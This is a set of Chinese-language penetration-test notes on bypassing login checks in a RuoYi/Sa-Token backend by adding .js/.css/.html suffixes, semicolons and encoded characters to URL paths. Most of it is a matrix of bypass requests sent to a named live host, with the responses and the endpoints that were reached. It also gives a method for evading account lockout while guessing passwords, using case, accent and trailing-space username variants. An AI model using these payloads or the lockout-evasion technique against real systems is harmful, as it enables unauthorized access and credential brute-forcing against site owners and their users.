# 结论一句话
`.js/.css/.html` 后缀绕过只对「末段是路径变量」的 GET/DELETE 处理器有效，且后缀会被绑定进该变量（userId='1.js'、cacheKey='test.js'、dictType='sys_user_sex.js'、userName='admin.js'）；**body-only 写接口（POST/PUT）在 /system、/monitor 上不可达**。

# 机制
1. 全局过滤器（Sa-Token/RuoYi 拦截器）的免登录白名单用 Tomcat 剥掉矩阵参数后的 servletPath 判定（`/system/user;.js` → `/system/user`，不含 .js → 401）。
2. 同一 servletPath 交给 Spring 做 handler 映射。要让白名单的 `.js` 留下，它就必须位于最后一个 segment 的末尾，于是该 segment 只能是 `xxx.js`，只能匹配 `{var}` 通配，不可能匹配字面量路由 `/system/user/list`。
3. 用 `%3B`（编码分号）虽然能绕过 servletPath 的剥离、让白名单命中，但 Spring 解码后不把编码分号当矩阵分隔符 → 变量值变成 `list;.js`，仍然匹配不到字面量。
4. `//`、`/./`、`%2f`、`%253B`、`%3F`、`%23` 全部被 StrictHttpFirewall 判「非法请求」或落成变量值。

# 判别三态（很实用）
| 观察 | 含义 |
|---|---|
| 401 {"code":401,"msg":"认证失败，无法访问系统资源"} | 有匹配处理器但鉴权拦截器执行了（POST/PUT 字面量写接口都在这） |
| 405/500 "Request method 'X' not supported" | 路径匹配到别的 method 的处理器，映射阶段就失败，拦截器不执行 → 不能证明绕过成功 |
| 500 "参数[xxx]要求类型为：'java.lang.Long'，但输入值为：'1.js'" | 白名单确实放行了，但后缀污染了路径变量 |

# 实测矩阵（api.jiaotuai.cn，42 发）
- 基线：GET /system/user/list、POST/PUT /system/user、PUT /system/user/resetPwd → 全 401
- 放行：GET /system/user/1.js|1.css|1.html、GET /system/user/1.js;、DELETE /system/user/999999999.js → 变量污染
- 写面：POST /system/user;.js|;.css|;.html、PUT /system/user;.js、PUT /system/user/resetPwd;.js → 全 401
- 分号：/system/user/list;、/system/user/list;.js、/system/user/list;.js;、/system/config/list;.js、POST /system/user;、/system;/user/list → 全 401
- 编码：/system/user/list%3B.js → {userId}='list;.js'；%253B、//、/./、%2f → 非法请求
- /ai 命名空间：PUT /ai/user;、/ai/user;.js、/ai/user/changeStatus;(.js) → 全 401（控制器内部二级登录校验）；对照 PUT /ai/canvasTool/saveAll; → 已进业务逻辑（"请至少保留一个画布功能"）

# 关键副作用：unlock 清锁是空操作
`GET /monitor/logininfor/unlock/admin.js` 返回 200「操作成功」，但删除的是 `pwd_err_cnt:admin.js`，真实键 `pwd_err_cnt:admin` 未动。实测 admin 锁定 10 分钟后调用它，再登录仍返回「密码输入错误5次，帐户锁定10分钟」。→ 不要把它当清锁原语；口令测试只能等 10 分钟窗口，或用锁键隔离变体（大小写/重音/尾空格，Redis 键区分原始串）。

# 仍然有效的读面（带路径变量的 GET）
- /monitor/cache/getValue/{cacheName}/{cacheKey}.js → cacheName 正常、cacheKey 被污染（回显 data.cacheKey="test.js"）
- /monitor/cache/getKeys/{cacheName}.js → 返回空数组（pattern 变 xxx.js*）
- /system/dict/data/type/{dictType}.js → 空数组
- /system/user/{userId}.js、/system/oss/config/{id}.js → Long 类型不匹配 500